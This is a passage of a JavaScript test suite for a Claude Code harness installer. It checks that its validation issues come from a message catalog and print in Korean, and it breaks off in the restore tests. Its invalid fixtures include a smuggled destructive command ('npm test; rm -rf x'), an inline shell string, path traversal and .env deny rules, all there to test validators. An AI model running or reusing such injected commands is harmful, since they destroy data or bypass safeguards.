// @ts-check
// Issue tests: every error and warning comes from the message catalog. The cases below make issues the way the commands
// do (blueprint checks over mutated fixtures, pairs, install, edit and protection plans, apply failures, validate, show,
// render, status, install records). Each issue has a catalog key whose English text is exactly its `message`, every
// issue message of the catalog is made by some case, and formatIssues prints the messages in Korean while the codes,
// paths and `[error]`/`[warning]` tags stay as they are.
// Why: `message` and `--json` must stay English and unchanged, while a Korean user reads every problem in Korean; a key
// that no case makes could hide a missing parameter, and an issue made without a key would print English in a Korean
// report.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync, readdirSync, rmSync, writeFileSync } from 'node:fs';
import { fileURLToPath } from 'node:url';
import { join } from 'node:path';
import { checkEnvExceptions, validateBlueprint } from '../scripts/lib/blueprint.mjs';
import { checkGeneratedNameClashes, checkPlanBlueprints, withPairLabel } from '../scripts/lib/links.mjs';
import { computePlan } from '../scripts/lib/plan.mjs';
import { computeProtectionPlan } from '../scripts/lib/protection.mjs';
import { applyPlan } from '../scripts/lib/apply.mjs';
import { computeRestorePlan } from '../scripts/lib/restore.mjs';
import { validateFiles, validateProject } from '../scripts/lib/validate.mjs';
import { readRecords } from '../scripts/lib/records.mjs';
import { collectStatus } from '../scripts/lib/status.mjs';
import { collectShow, plannedFileOf, renderRecordedFile } from '../scripts/lib/show.mjs';
import { editSettings, SettingsParseError } from '../scripts/lib/settings.mjs';
import { formatIssues, issueMessage } from '../scripts/lib/preview.mjs';
import { loadRecipes, validateHookParams } from '../scripts/lib/recipes.mjs';
import { defaultIo } from '../scripts/lib/fsutil.mjs';
import { CONVENTIONS_CONFIDENCES } from '../scripts/lib/constants.mjs';
import { EN, copyIssue, hasMessage, issue, placeholdersOf, ref, refOf, t } from '../scripts/lib/messages.mjs';
import { main } from '../scripts/kit.mjs';
import {
  loadBlogPair, loadConventionsBlueprint, loadFeatureBlueprint, loadPlanningBlueprint, makeTempProject, removeTempProject,
} from './helpers.mjs';

/** @typedef {import('../scripts/lib/types.mjs').Issue} Issue */
/** @typedef {import('../scripts/lib/types.mjs').Blueprint} Blueprint */

const ROOT = fileURLToPath(new URL('..', import.meta.url));
const recipes = loadRecipes(join(ROOT, 'recipes'));
const home = makeTempProject({});
const NOW = '2026-12-10T08:30:00Z';
// Hangul syllables and jamo, as in docs.test.mjs.
const HANGUL = /[ᄀ-ᇿ㄰-㆏가-힯]/;

/** @param {Record<string, unknown>} [extra] */
const deps = (extra = {}) => ({ recipes, homeDir: home, now: NOW, kitVersion: '0.1.0', ...extra });

/** @type {Array<{ tag: string, issue: Issue }>} every issue the cases made, with the case that made it */
const made = [];
/** @type {string[]} temporary projects, removed after the tests */
const projects = [];

/** @param {string} tag @param {Issue[] | undefined} issues */
const collect = (tag, issues) => { for (const i of issues ?? []) made.push({ tag, issue: i }); };
/** @param {{ ok: boolean, issues?: Issue[] }} result the result of show, render or a file lookup @returns {Issue[]} */
const issuesOf = (result) => result.issues ?? [];
/** @param {Record<string, string>} [files] @returns {string} */
const project = (files = {}) => {
  const dir = makeTempProject(files);
  projects.push(dir);
  return dir;
};
/**
 * A project with the blueprints (one, or a pair) installed through plan and apply.
 * @param {Blueprint | Blueprint[]} bps
 * @param {string} [dir]
 * @returns {string}
 */
const installed = (bps, dir = project()) => {
  const plan = computePlan(dir, bps, deps());
  assert.equal(plan.ok, true, JSON.stringify(plan.issues));
  assert.equal(applyPlan(dir, plan, { now: NOW }).ok, true);
  return dir;
};
/** @param {string} dir @param {string} rel @param {(data: any) => void} change */
const editJson = (dir, rel, change) => {
  const data = JSON.parse(readFileSync(join(dir, rel), 'utf8'));
  change(data);
  writeFileSync(join(dir, rel), JSON.stringify(data, null, 2));
};

// --- Blueprint checks: each fixture with one value replaced or removed, at every field path. ---------------------------

const BAD = [undefined, null, '', 7, true, [], {}, [''], [null], 'Bad Name', '../x', '!`ls`', 'x\ny', 'handoff.md', 'interview.md',
  'mcp__x', 'Writer', 'role:nope', 'project', 'a'.repeat(45), 'feature-playbook', '2026-02-30', 'zzz', 'src/a.js:30-12', '.env',
  { planFrom: 'x' }, { feeds: [] }, { feeds: ['blog', 'blog'] }, { feeds: ['feature-x'] }, { extra: 1 }, [{}], ['.env.local'], Array.from({ length: 25 }, (_, i) => `.env.t${i}.example`), ['nope'], [1]];

/** @param {unknown} v @returns {Array<Array<string | number>>} every field path of a JSON value */
function pathsOf(v, prefix = /** @type {Array<string | number>} */ ([])) {
  const out = [prefix];
  if (Array.isArray(v)) v.forEach((x, i) => out.push(...pathsOf(x, [...prefix, i])));
  else if (v !== null && typeof v === 'object') for (const [k, x] of Object.entries(v)) out.push(...pathsOf(x, [...prefix, k]));
  return out;
}
/** @param {unknown} root @param {Array<string | number>} at @param {unknown} value @returns {unknown} */
function replaced(root, at, value) {
  if (at.length === 0) return value;
  const copy = structuredClone(root);
  /** @type {any} */
  let cur = copy;
  for (const k of at.slice(0, -1)) cur = cur[k];
  const last = at[at.length - 1];
  if (value === undefined) {
    if (Array.isArray(cur)) cur.splice(Number(last), 1);
    else delete cur[last];
  } else {
    cur[last] = structuredClone(value);
  }
  return copy;
}

const fixtures = [loadFeatureBlueprint(), loadConventionsBlueprint(), loadPlanningBlueprint(), ...loadBlogPair()];
fixtures.forEach((fixture, n) => {
  for (const at of pathsOf(fixture)) {
    for (const value of BAD) collect(`bp ${n} ${at.join('.')}`, validateBlueprint(replaced(fixture, at, value), { recipes }));
  }
});
for (const value of [null, [], 'x']) collect('bp top', validateBlueprint(value, { recipes }));
{
  // Tooling-bound parameters (a formatter or linter the project does not have), a scope a recipe does not allow, and
  // planning flows that end without the handoff check.
  const bp = loadFeatureBlueprint();
  bp.hooks = [
    { recipe: 'auto-format', scope: 'role:planner', params: { formatter: ['prettier'] } },
    { recipe: 'lint-feedback', scope: 'entry', params: { linter: ['eslint'] } },
  ];
  for (const tooling of [{ languages: [], packageManager: null, formatters: [], linters: [], migrationDirs: [], lockfiles: [] },
    { languages: [], packageManager: null, formatters: ['biome'], linters: ['ruff'], migrationDirs: [], lockfiles: [] }]) {
    collect('detected', validateBlueprint(bp, { recipes, tooling }));
  }
  const roleOnly = new Map(recipes);
  roleOnly.set('output-check', { .../** @type {import('../scripts/lib/types.mjs').Recipe} */ (recipes.get('output-check')), scopes: ['role'] });
  collect('scope', validateBlueprint({ ...loadFeatureBlueprint(), hooks: [{ recipe: 'output-check', scope: 'entry', params: { checklist: ['x'] } }] }, { recipes: roleOnly }));
  collect('scope', validateBlueprint({ ...loadFeatureBlueprint(), hooks: [{ recipe: 'env-guard', scope: 'entry', params: {} }] }, { recipes }));
  const planning = loadPlanningBlueprint();
  collect('unchecked', validateBlueprint({ ...planning, hooks: [] }, { recipes }));
  // Fields of the other kind, names that are too long or taken twice, overrides of every wrong shape.
  const execution = loadBlogPair()[1];
  collect('kind', validateBlueprint({ ...planning, workDir: 'work/x' }, { recipes }));
  collect('kind', validateBlueprint({ ...execution, outputsDir: 'docs/x', interview: ['q?'], sharedSkills: ['x'] }, { recipes }));
  collect('kind', validateBlueprint({ ...execution, links: { planFrom: 'blog' } }, { recipes }));
  // The result docs folder (0.3.0): on a planning blueprint, empty, unsafe, with the process notes or the harness files,
  // and overlapping the task folders.
  collect('docs', validateBlueprint({ ...planning, docsDir: 'docs/feature' }, { recipes }));
  for (const docsDir of ['', '../docs', '.work/docs', '.claude/docs', '.work/sdd/docs', 'docs/feature']) {
    collect('docs', validateBlueprint({ ...execution, docsDir, workDir: docsDir === 'docs/feature' ? 'docs' : execution.workDir }, { recipes }));
  }
  // The project's CLAUDE.md (0.4.0): every wrong shape, an import, and evidence that is missing, unsafe or secret.
  const line = { text: 'Run `npm test`', evidence: ['package.json'] };
  for (const claudeMd of ['x', {}, { zz: [line] }, { commands: 'x' }, { commands: ['x'] }, { commands: [{ ...line, text: '' }] },
    { commands: [{ ...line, text: 'See @README.md' }] }, ...[[], ['../x'], ['.env']].map((evidence) => ({ commands: [{ ...line, evidence }] }))]) {
    collect('claudeMd', validateBlueprint({ ...loadFeatureBlueprint(), claudeMd }, { recipes }));
  }
  // The files a new worktree gets (0.5.1): on a planning blueprint, and every wrong shape.
  const item = { pattern: '.env', reason: 'why' };
  collect('worktree', validateBlueprint({ ...planning, worktreeInclude: [item] }, { recipes }));
  for (const worktreeInclude of [[], ['x'], [{ ...item, reason: '' }], [{ ...item, pattern: '../x' }], [{ ...item, pattern: 'node_modules/' }], [item, item]]) {
    collect('worktree', validateBlueprint({ ...loadFeatureBlueprint(), worktreeInclude }, { recipes }));
  }
  const long = loadConventionsBlueprint();
  long.name = 'a'.repeat(30);
  /** @type {import('../scripts/lib/types.mjs').Conventions} */ (long.conventions).roles = ['planner', 'planner'];
  long.roles[1].id = long.roles[0].id;
  collect('names', validateBlueprint(long, { recipes }));
  const hash = 'a'.repeat(64);
  for (const overrides of [3, [3], [{ path: '', baseHash: 'x', content: '', zz: 1 }], [{ path: 'a.md', baseHash: hash, content: 'x' }, { path: 'a.md', baseHash: hash, content: '!`x`' }]]) {
    collect('overrides shape', validateBlueprint({ ...loadFeatureBlueprint(), overrides }, { recipes }));
  }
  for (const r of recipes.values()) {
    for (const name of Object.keys(r.params)) {
      for (const value of [undefined, [], ['x\n'], Array.from({ length: 30 }, () => 'a'), ['!'], 'x']) collect(`params ${r.id}`, validateHookParams(r, { [name]: value }));
    }
  }
  collect('env', checkEnvExceptions(['.env.example', '.env.sample', '.env.a.example'], recipes, { listPath: 'L', itemPath: (i) => `L[${i}]`, withBashCheck: true }));
}

// --- Stages, test-first commands, models, areas and rounds (0.2.0). --------------------------------------------------------
{
  const feature = loadFeatureBlueprint();
  const planning = loadPlanningBlueprint();
  const tdd = { testCommand: 'npm test' };
  /** @param {(bp: any) => void} change @param {Blueprint} [base] */
  const variant = (change, base = feature) => { const bp = structuredClone(base); change(bp); return bp; };
  // A test-first flow: the planner writes the spec, the tester the acceptance tests, the implementer builds, the reviewer verifies.
  const testFirst = variant((bp) => {
    bp.tdd = tdd;
    bp.flow = [
      { ...bp.flow[0] }, { ...bp.flow[2], step: 2, stage: 'tests' }, { ...bp.flow[1], step: 3 }, { ...bp.flow[3] },
    ];
  });
  const code = { languages: ['javascript'], packageManager: 'npm', formatters: [], linters: [], migrationDirs: [], lockfiles: [] };
  const cases = [
    { ...feature, schemaVersion: 1 },
    { ...feature, fixRounds: 0 },
    { ...planning, tdd },
    ...[3, { testCommand: 'npm test', zz: 1 }, { testCommand: 'npm test; rm -rf x' }, { testCommand: 'npm test --watch' }, { testCommand: 'npm test', verifyCommands: [] }]
      .map((t) => ({ ...feature, tdd: t })),
    { ...feature, tdd },
    { ...testFirst, tdd: undefined },
    testFirst,
    variant((bp) => { bp.roles[0].model = 'gpt-4'; }),
    variant((bp) => { bp.roles[0].area = 'x'; }, planning),
    variant((bp) => { bp.roles[1].area = 'Back End'; }),
    variant((bp) => { bp.roles[1].area = 'backend'; bp.roles[2].area = 'backend'; }),
    variant((bp) => { bp.flow = bp.flow.slice(0, 3); }),
    variant((bp) => { bp.flow[1].stage = 'spec'; }),
    variant((bp) => { bp.flow[0].stage = 'build'; bp.flow[1].stage = 'spec'; }),
    variant((bp) => { bp.flow[3].role = 'tester'; }),
    variant((bp) => { bp.flow[2].role = 'planner'; }, planning),
    variant((bp) => { bp.flow[0].output = 'Plan.md'; }),
  ];
  for (const bp of cases) collect('stages', validateBlueprint(bp, { recipes }));
  collect('stages', validateBlueprint(feature, { recipes, tooling: code }));
}

// --- Pairs. ------------------------------------------------------------------------------------------------------------
{
  const [planning, execution] = loadBlogPair();
  const feature = loadFeatureBlueprint();
  const cases = [
    [execution], [planning, execution], [feature, execution], [{ ...planning, links: null }, { ...planning, name: 'news-plan', outputsDir: 'docs/news-plan', links: null }],
    [{ ...planning, links: null }, execution], [planning, { ...execution, links: {} }], [planning, { ...execution, links: { planFrom: 'news-plan' } }],
    [{ ...planning, name: 'blog', links: null }, { ...execution, links: null }], [planning, { ...execution, projectBaseline: { envProtection: false, envExceptions: [] } }],
    [{ ...planning, outputsDir: 'docs' }, { ...execution, workDir: 'docs/blog' }],
  ];
  for (const bps of cases) collect('pair', checkPlanBlueprints(/** @type {Blueprint[]} */ (bps)));
  /** @param {string} name @param {string[]} roles @returns {Blueprint} only the fields the name check reads */
  const named = (name, roles) => /** @type {Blueprint} */ (/** @type {unknown} */ ({ name, roles: roles.map((id) => ({ id })) }));
  collect('pair', checkGeneratedNameClashes(named('y-z-playbook', []), named('y', ['z'])));
  collect('pair', checkGeneratedNameClashes(named('y', ['z']), named('y', ['z'])));
  collect('pair count', computePlan(project(), [planning, execution, feature], deps()).issues);
}

// --- Agent, skill and hook files. ---------------------------------------------------------------------------------------
{
  /** @param {string[]} lines @param {string} [body] */
  const fm = (lines, body = 'Body\n') => `---\n${lines.join('\n')}\n---\n${body}`;
  const files = [
    ['.claude/agents/a-b.md', 'no frontmatter'],
    ['.claude/agents/a-b.md', fm([])],
    ['.claude/agents/a-b.md', fm(['name: a-b', 'description: d', 'tools: Read, Bash, Nope', 'model: x', 'permissionMode: y', 'skills: missing-skill', 'weird: 1'])],
    ['.claude/agents/a-b.md', fm(['name: Bad_Name', 'description: d'])],
    ['.claude/agents/a-b.md', fm(['name: other', 'description: d'])],
    ['.claude/agents/a-b.md', '---\nname: [unclosed\n---\n'],
    ['.claude/agents/a-b.md', 3],
    ['.claude/agents/a-b.md', fm(['name: a-b', 'description: d', 'hooks: 3'])],
    ['.claude/agents/a-b.md', fm(['name: a-b', 'description: d', 'hooks:', '  Stop: 3'])],
    ['.claude/agents/a-b.md', fm(['name: a-b', 'description: d', 'hooks:', '  Stop:', '    - 3'])],
    ['.claude/agents/a-b.md', fm(['name: a-b', 'description: d', 'hooks:', '  Stop:', '    - hooks:', '        - 3'])],
    ['.claude/agents/a-b.md', fm(['name: a-b', 'description: d', 'hooks:', '  Stop:', '    - type: command', '      command: node'])],
    ['.claude/agents/a-b.md', fm(['name: a-b', 'description: d', 'hooks:', '  Nope:', '    - hooks:', '        - type: http', '          url: x'])],
    ['.claude/agents/a-b.md', fm(['name: a-b', 'description: d', 'hooks:', '  Stop:', '    - hooks:', '        - type: command', '          command: node',
      '          args:', '            - $CLAUDE_PROJECT_DIR/.claude/hooks/x.mjs', '            - ${CLAUDE_PROJECT_DIR}/scripts/y.mjs', '          once: true'])],
    ['.claude/agents/a-b.md', fm(['name: a-b', 'description: d', 'hooks:', '  Stop:', '    - hooks:', '        - type: command', '          command: "node ${CLAUDE_PROJECT_DIR}/scripts/x.mjs"'])],
    ['.claude/skills/s-x/SKILL.md', fm(['name: other', `description: ${'d'.repeat(1600)}`, 'when_to_use: w', 'zz: 1'], 'x\n'.repeat(600))],
    ['.claude/skills/s-x-playbook/SKILL.md', fm(['name: s-x-playbook', 'description: d'])],
    ['.claude/skills/s-x/SKILL.md', fm(['name: s-x'])],
  ];
  for (const owned of [true, false]) {
    for (const onDisk of [true, false]) {
      collect('files', validateFiles(files.map(([path, content]) => ({ path: String(path), content: /** @type {string} */ (content), owned })), {
        skillNames: new Set(['s-x']), fileExists: (rel) => rel.endsWith('y.mjs'), recipes, onDisk,
      }));
    }
  }
  const throwing = { has() { throw new Error('boom'); } };
  collect('internal', validateFiles([{ path: '.claude/agents/a-b.md', content: fm(['name: a-b', 'description: d', 'skills: x']), owned: true }],
    { skillNames: /** @type {Set<string>} */ (/** @type {unknown} */ (throwing)), fileExists: () => true }));
}

// --- Install plans: conflicts, names that are taken, settings.json that cannot be changed. -----------------------------
{
  const bp = loadFeatureBlueprint();
  const personal = makeTempProject({ '.claude/skills/feature/SKILL.md': '---\nname: feature\ndescription: d\n---\n', '.claude/commands/feature.md': 'x' });
  projects.push(personal);
  const taken = project({
    '.claude/commands/feature-planner-playbook.md': 'x',
    '.claude/agents/other.md': '---\nname: feature-planner\ndescription: d\n---\n',
    '.claude/skills/other/SKILL.md': '---\nname: feature-conventions\ndescription: d\n---\n',
    '.claude/agents/feature-tester.md': 'mine',
  });
  collect('taken', computePlan(taken, loadConventionsBlueprint(), deps({ homeDir: personal })).issues);
  const personalBlog = makeTempProject({ '.claude/skills/blog/SKILL.md': '---\nname: blog\ndescription: d\n---\n', '.claude/commands/blog-writer-playbook.md': 'x' });
  projects.push(personalBlog);
  collect('taken pair', computePlan(taken, loadBlogPair(), deps({ homeDir: personalBlog })).issues);
  collect('baseline', computePlan(project({ '.claude/hooks/harness-kit/env-guard.mjs': '// mine\n' }), bp, deps()).issues);
  collect('evidence', computePlan(project(), loadConventionsBlueprint(), deps()).issues);
  const claudeMd = { commands: [{ text: 'Run `npm test`', evidence: ['package.json'] }] };
  collect('claudeMd evidence', computePlan(project(), { ...bp, claudeMd }, deps()).issues);
  collect('claudeMd exists', computePlan(project({ 'package.json': '{}', 'AGENTS.md': 'x' }), { ...bp, claudeMd }, deps()).issues);
  const worktreeInclude = [{ pattern: '.env', reason: 'why' }];
  collect('worktree exists', computePlan(project({ '.worktreeinclude': 'x\n' }), { ...bp, worktreeInclude }, deps()).issues);
  collect('worktree twice', computePlan(project(), [{ ...bp, worktreeInclude }, { ...bp, name: 'other', worktreeInclude }], deps({ edit: true })).issues);
  collect('claudeMd twice', computePlan(project({ 'package.json': '{}' }), loadBlogPair().map((b) => ({ ...b, claudeMd })), deps()).issues);
  const texts = ['[1]', '{"permissions":3}', '{"permissions":{"deny":3}}', '{"hooks":3}', '{"hooks":{"PreToolUse":3}}', '{ // c\n}', '{"a": 1.0}'];
  for (const text of texts) {
    const dir = project({ '.claude/settings.json': text });
    collect('settings plan', computePlan(dir, bp, deps()).issues);
    collect('settings validate', validateProject(dir));
    for (const level of /** @type {const} */ (['full', 'deny-only'])) collect('settings protection', computeProtectionPlan(dir, { level }, { recipes, kitVersion: '0.1.0' }).issues);
  }
  // apply refuses a plan with conflicts and errors: each conflict is a PLAN_CONFLICT with the entry's reason.
  const refused = computePlan(taken, bp, deps({ homeDir: personal }));
  collect('refused', applyPlan(taken, refused, {}).issues);
  collect('refused', applyPlan(taken, { ...refused, entries: [{ path: 'a.md', kind: 'agent', owner: 'harness', content: '', status: 'conflict' }] }, {}).issues);
}

// --- An installed project changed by hand: records, edits, removals, links, protection, validate, show, render. --------
{
  const dir = installed(loadFeatureBlueprint());
  const pairDir = installed(loadBlogPair());
  // Files changed or removed by hand, a broken settings.json entry, an evidence file gone.
  const conv = installed(loadConventionsBlueprint(), project({ 'src/server.js': 'x', 'src/users.js': 'x', 'src/lib/http.js': 'x', 'tests/users.test.js': 'x', 'package.json': '{}' }));
  rmSync(join(conv, 'src/users.js'));
  rmSync(join(conv, '.claude/agents/feature-planner.md'));
  rmSync(join(conv, '.claude/skills/feature-tester-playbook'), { recursive: true });
  writeFileSync(join(conv, '.claude/agents/feature-reviewer.md'), 'changed by hand');
  editJson(conv, '.claude/settings.json', (s) => { s.permissions.deny = s.permissions.deny.slice(1); });
  collect('validate', validateProject(conv, defaultIo, { recipes }));
  // A recorded hook script the user changed, which the edit no longer needs; a missing recorded file with an override.
  const edited = installed({ ...loadFeatureBlueprint(), hooks: [...loadFeatureBlueprint().hooks, { recipe: 'bash-confirm', scope: 'role:tester', params: {} }] });
  writeFileSync(join(edited, '.claude/hooks/harness-kit/bash-confirm.mjs'), '// mine\n');
  rmSync(join(edited, '.claude/agents/feature-planner.md'));
  const planner = '.claude/agents/feature-planner.md';
  const reviewer = '.claude/agents/feature-reviewer.md';
  writeFileSync(join(edited, reviewer), readFileSync(join(edited, reviewer), 'utf8').replace('description:', 'description: edited'));
  const overrides = [
    { path: planner, baseHash: 'a'.repeat(64), content: 'x' },
    { path: '.claude/agents/feature-nope.md', baseHash: 'a'.repeat(64), content: 'x' },
    { path: '.claude/agents/feature-tester.md', baseHash: 'a'.repeat(64), content: 'x' },
    { path: reviewer, baseHash: 'a'.repeat(64), content: 'x' },
  ];
  collect('overrides', computePlan(edited, { ...loadFeatureBlueprint(), overrides }, deps({ edit: true })).issues);
  const reviewerHash = /** @type {{ files: Array<{ path: string, currentSha256: string }> }} */ (/** @type {any} */ (collectShow(edited, 'feature', recipes)).report).files.find((f) => f.path === reviewer)?.currentSha256;
  collect('overrides', computePlan(edited, { ...loadFeatureBlueprint(), overrides: [{ path: reviewer, baseHash: reviewerHash, content: '---\nname: feature-reviewer\ndescription: d\nhooks:\n  Stop:\n    - hooks: []\n---\nx\n' }] }, deps({ edit: true })).issues);
  collect('overrides', computePlan(edited, { ...loadFeatureBlueprint(), name: 'other', overrides }, deps({ edit: true })).issues);
  collect('overrides', computePlan(project(), { ...loadFeatureBlueprint(), overrides }, deps()).issues);
  const newRole = structuredClone(loadFeatureBlueprint());
  newRole.roles[0].id = 'architect';
  newRole.flow[0].role = 'architect';
  collect('overrides', computePlan(edited, { ...newRole, overrides: [{ path: '.claude/agents/feature-architect.md', baseHash: 'a'.repeat(64), content: 'x' }] }, deps({ edit: true })).issues);
  collect('cleanup', computePlan(edited, [], deps({ remove: ['feature'] })).issues);
  const custom = installed(loadFeatureBlueprint());
  const tester = '.claude/agents/feature-tester.md';
  writeFileSync(join(custom, tester), readFileSync(join(custom, tester), 'utf8').replace('description:', 'description: edited'));
  const show = /** @type {any} */ (collectShow(custom, 'feature', recipes)).report;
  const content = readFileSync(join(custom, tester), 'utf8');
  const withOverride = { ...loadFeatureBlueprint(), overrides: [{ path: tester, baseHash: show.files.find((/** @type {any} */ f) => f.path === tester).currentSha256, content }] };
  const accepted = computePlan(custom, withOverride, deps({ edit: true }));
  assert.equal(applyPlan(custom, accepted, { now: NOW }).ok, true, JSON.stringify(accepted.issues));
  rmSync(join(custom, tester));
  collect('overrides', computePlan(custom, withOverride, deps({ edit: true })).issues);
  // Removals and blueprints that name the same harness, or none that is installed.
  collect('removals', computePlan(dir, [loadFeatureBlueprint(), loadFeatureBlueprint()], deps({ remove: ['feature', 'feature', 'nope'] })).issues);
  collect('removals', computePlan(project(), [], deps({ remove: ['nope'] })).issues);
  collect('removals', computePlan(dir, [loadFeatureBlueprint(), { ...loadFeatureBlueprint(), name: 'other', projectBaseline: { envProtection: false, envExceptions: [] } }], deps({ edit: true })).issues);
  // Links of an edit plan.
  const [planning, execution] = loadBlogPair();
  collect('links', computePlan(pairDir, [], deps({ remove: ['blog-plan'] })).issues);
  collect('links', computePlan(pairDir, [{ ...planning, links: null }], deps({ edit: true })).issues);
  const asExecutionFlow = planning.flow.map((f, i) => ({ ...f, stage: ['spec', 'build', 'build', 'verify'][i] }));
  collect('links', computePlan(pairDir, [{ ...planning, kind: 'execution', flow: asExecutionFlow, workDir: 'work/x', outputsDir: undefined, interview: undefined, links: null }], deps({ edit: true })).issues);
  collect('links', computePlan(pairDir, [{ ...planning, outputsDir: '.work/sdd/x' }], deps({ edit: true })).issues);
  collect('links', computePlan(pairDir, [{ ...execution, workDir: '.work/plan/w' }], deps({ edit: true })).issues);
  collect('links', computePlan(pairDir, [{ ...planning, outputsDir: 'docs/feature/plan' }, { ...execution, docsDir: 'docs/feature' }], deps({ edit: true })).issues);
  collect('links', computePlan(pairDir, [{ ...execution, links: { planFrom: 'nope-plan' } }], deps({ edit: true })).issues);
  collect('links', computePlan(dir, [{ ...execution, links: { planFrom: 'feature' } }], deps({ edit: true })).issues);
  collect('links', computePlan(dir, [{ ...planning, links: { feeds: ['feature'] } }], deps({ edit: true })).issues);
  collect('links', computePlan(project(), [{ ...execution, links: { planFrom: 'feature' } }, loadFeatureBlueprint()], deps({ edit: true })).issues);
  collect('links', computePlan(project(), [{ ...planning, links: { feeds: ['blog'] } }, { ...execution, links: null }], deps({ edit: true })).issues);
  collect('links', computePlan(pairDir, [execution], deps({ remove: ['blog-plan'] })).issues);
  collect('render', issuesOf(renderRecordedFile(pairDir, 'blog', 'x.md', recipes)));
  // Installed links that do not hold any more: a linked record gone, one that does not link back, one of the wrong kind.
  const linked = installed(loadBlogPair());
  editJson(linked, '.claude/harness-kit/blog-plan.json', (r) => { delete r.blueprint.links; });
  collect('validate links', validateProject(linked));
  editJson(linked, '.claude/harness-kit/blog-plan.json', (r) => { r.kind = 'execution'; });
  collect('validate links', validateProject(linked));
  rmSync(join(linked, '.claude/harness-kit/blog-plan.json'));
  collect('validate links', validateProject(linked));
  // The linked record broken by hand: its links cannot be checked, its files cannot be rendered as written.
  const broken = installed(loadBlogPair());
  editJson(broken, '.claude/harness-kit/blog-plan.json', (r) => { r.blueprint.roles = 3; });
  collect('broken link', computePlan(broken, [planning], deps({ edit: true })).issues);
  collect('broken link', computePlan(broken, [{ ...execution, workDir: 'work/blog2' }], deps({ edit: true })).issues);
  collect('broken link', computePlan(broken, [], deps({ remove: ['blog'], edit: true })).issues);
  collect('render', issuesOf(renderRecordedFile(broken, 'blog', '.claude/agents/blog-writer.md', recipes)));
  collect('render', issuesOf(renderRecordedFile(broken, 'blog-plan', '.claude/agents/blog-plan-writer.md', recipes)));
  editJson(broken, '.claude/harness-kit/blog-plan.json', (r) => { r.blueprint = 3; });
  collect('render', issuesOf(renderRecordedFile(broken, 'blog-plan', '.claude/agents/blog-plan-writer.md', recipes)));
  collect('render', issuesOf(renderRecordedFile(broken, 'blog', 'x.md', recipes)));
  collect('render', issuesOf(renderRecordedFile(broken, 'nope', 'x.md', recipes)));
  collect('render', issuesOf(collectShow(project(), 'nope', recipes)));
  collect('render', issuesOf(plannedFileOf(/** @type {any} */ ({ rendered: [] }), 'x.md')));
  collect('render', issuesOf(plannedFileOf(/** @type {any} */ ({ rendered: [{ path: 'a.md', owner: 'harness', content: '' }] }), 'x.md')));
  // Install records that cannot be read.
  writeFileSync(join(broken, '.claude/harness-kit/blog-plan.json'), '{ broken');
  collect('records', computePlan(broken, [], deps({ remove: ['blog-plan'] })).issues);
  const records = project({
    '.claude/harness-kit/_project.json': JSON.stringify({ schemaVersion: 1, files: [] }),
    '.claude/harness-kit/a.json': JSON.stringify({ schemaVersion: 1, files: [], name: '' }),
    '.claude/harness-kit/b.json': JSON.stringify({ schemaVersion: 99 }),
    '.claude/harness-kit/c.json': JSON.stringify({ schemaVersion: 1, files: 3 }),
    '.claude/harness-kit/d.json': JSON.stringify({ schemaVersion: 1, files: [], name: 'd', blueprint: { roles: 3, hooks: 'x' } }),
  });
  collect('records', readRecords(records).issues);
  collect('records', readRecords(records, { ...defaultIo, readdirSync: () => { throw new Error('EACCES'); } }).issues);
  for (const [file, data] of [['_project.json', { schemaVersion: 1, files: [], envProtection: { enabled: true, choice: 'x' } }], ['_project.json', { schemaVersion: 1, files: [], envProtection: {}, scriptUsers: 3 }]]) {
    collect('records', readRecords(project({ [`.claude/harness-kit/${file}`]: JSON.stringify(data) })).issues);
  }
  const status = project({ '.claude/agents/a.md': 'x', '.claude/skills/s/SKILL.md': '---\nname: [x\n---\n' });
  const unreadable = { ...defaultIo, readFileSync: (/** @type {any} */ p, /** @type {any[]} */ ...rest) => { if (String(p).endsWith('a.md')) throw new Error('EACCES'); return defaultIo.readFileSync(p, ...rest); } };
  collect('status', collectStatus(status, home, { kitVersion: '0', io: /** @type {any} */ (unreadable) }).issues);
  collect('status', collectStatus(records, home, { kitVersion: '0' }).issues);
  // Protection plans over an installed protection: entries changed by hand, a script changed by hand, a lossy settings.json.
  const prot = installed(loadFeatureBlueprint());
  editJson(prot, '.claude/settings.json', (s) => { s.permissions.deny = s.permissions.deny.slice(1); s.hooks.PreToolUse[0].matcher = 'Bash|Read'; });
  writeFileSync(join(prot, '.claude/hooks/harness-kit/env-guard.mjs'), '// mine\n');
  for (const level of /** @type {const} */ (['full', 'deny-only', 'off'])) collect('protection', computeProtectionPlan(prot, { level }, { recipes, kitVersion: '0.1.0' }).issues);
  editJson(prot, '.claude/harness-kit/_project.json', (r) => { r.envProtection.denyRules.push('Read(!**/.env x)'); });
  collect('protection', computeProtectionPlan(prot, { level: 'deny-only' }, { recipes, kitVersion: '0.1.0' }).issues);
  collect('protection', computeProtectionPlan(prot, { level: 'full', exceptions: ['.env.local'] }, { recipes, kitVersion: '0.1.0' }).issues);
  const handEdited = installed(loadFeatureBlueprint());
  writeFileSync(join(handEdited, '.claude/hooks/harness-kit/env-guard.mjs'), '// mine\n');
  collect('protection', computeProtectionPlan(handEdited, { level: 'deny-only' }, { recipes, kitVersion: '0.1.0' }).issues);
  const stillRun = installed(loadFeatureBlueprint());
  editJson(stillRun, '.claude/settings.json', (s) => { s.hooks.Stop = [{ hooks: [{ type: 'command', command: 'node', args: ['${CLAUDE_PROJECT_DIR}/.claude/hooks/harness-kit/env-guard.mjs'] }] }]; });
  collect('protection', computeProtectionPlan(stillRun, { level: 'deny-only' }, { recipes, kitVersion: '0.1.0' }).issues);
  const lossy = installed(loadFeatureBlueprint());
  writeFileSync(join(lossy, '.claude/settings.json'), readFileSync(join(lossy, '.claude/settings.json'), 'utf8').replace('{', '{\n  "extra": 1.0,'));
  for (const [level, exceptions] of /** @type {const} */ ([['deny-only', undefined], ['full', ['.env.sample']], ['off', undefined]])) {
    collect('protection', computeProtectionPlan(lossy, { level, ...(exceptions ? { exceptions: [...exceptions] } : {}) }, { recipes, kitVersion: '0.1.0' }).issues);
  }
  collect('protection', computePlan(lossy, { ...loadFeatureBlueprint(), name: 'other', projectBaseline: { envProtection: true, envExceptions: ['.env.sample'] } }, deps()).issues);
}

// --- restore plans: no such backup, and backups that cannot be restored. ------------------------------------------------
{
  const dir = installed(loadFeatureBlueprint());
  collect('restore', computeRestorePlan(dir, '20261210-083000').issues);
  const bp = loadFeatureBlueprint();
  const edit = computePlan(dir, { ...bp, roles: bp.roles.map((r) => ({ ...r, description: `${r.description} Now.` })) }, deps({ edit: true }));
  const stamp = /** @type {string} */ (applyPlan(dir, edit, { now: NOW }).backupDir).split('/').pop() ?? '';
